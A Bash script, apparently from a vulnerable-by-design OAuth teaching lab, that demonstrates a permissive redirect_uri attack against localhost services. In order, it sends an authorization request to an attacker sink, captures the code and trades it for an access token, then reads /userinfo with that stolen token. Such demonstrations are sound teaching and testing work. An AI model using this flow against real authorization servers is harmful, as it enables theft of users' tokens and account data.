#!/usr/bin/env bash
# Demonstra a falha de redirect_uri permissivo (somente com VULN_MODE=true).
# Uso: ./scripts/ataque-redirect-uri.sh [CLIENTE] [AUTORIZADOR] [USER]
# Exemplo: ./scripts/ataque-redirect-uri.sh http://localhost:3010 http://localhost:3012 admin

set -euo pipefail

CLIENTE="${1:-http://localhost:3010}"
AUTORIZADOR="${2:-http://localhost:3012}"
USUARIO="${3:-admin}"

# O atacante gera o próprio par PKCE.
VERIFIER=$(head -c 32 /dev/urandom | base64 | tr '+/' '-_' | tr -d '=\n')
CHALLENGE=$(printf '%s' "$VERIFIER" | openssl dgst -sha256 -binary | base64 | tr '+/' '-_' | tr -d '=\n')

SINK="${CLIENTE}/attacker-sink"
AUTH_URL="${AUTORIZADOR}/authorize?response_type=code&client_id=lab-client&redirect_uri=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$SINK")&scope=openid%20profile%3Aread&code_challenge=${CHALLENGE}&code_challenge_method=S256&login_hint=${USUARIO}"

echo "[1] URL de autorização com redirect_uri do atacante:"
echo "    ${AUTH_URL:0:120}..."
echo

LOCATION=$(curl -s -D - -o /dev/null "$AUTH_URL" | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation: //')
echo "[2] O Authorization Server respondeu com redirect para:"
echo "    ${LOCATION}"
echo

curl -s -o /dev/null "${LOCATION}"
echo "[3] O endpoint do atacante recebeu o código:"
curl -s "${CLIENTE}/attacker-codes"
echo

CODE=$(echo "$LOCATION" | sed 's/.*code=\([^&]*\).*/\1/')
TOKEN_JSON=$(curl -s -X POST "${AUTORIZADOR}/token" \
  -H 'content-type: application/x-www-form-urlencoded' \
  --data-urlencode "grant_type=authorization_code" \
  --data-urlencode "code=${CODE}" \
  --data-urlencode "redirect_uri=${SINK}" \
  --data-urlencode "client_id=lab-client" \
  --data-urlencode "code_verifier=${VERIFIER}")

echo "[4] Troca do código por token (feita pelo atacante):"
echo "$TOKEN_JSON" | head -c 240
echo
echo

AT=$(echo "$TOKEN_JSON" | python3 -c 'import json,sys;print(json.load(sys.stdin).get("access_token",""))')
if [ -n "$AT" ]; then
  echo "[5] /userinfo com o token roubado:"
  curl -s -H "Authorization: Bearer $AT" "${AUTORIZADOR}/userinfo"
  echo
else
  echo "[5] Nenhum token emitido (o servidor recusou a troca)."
fi
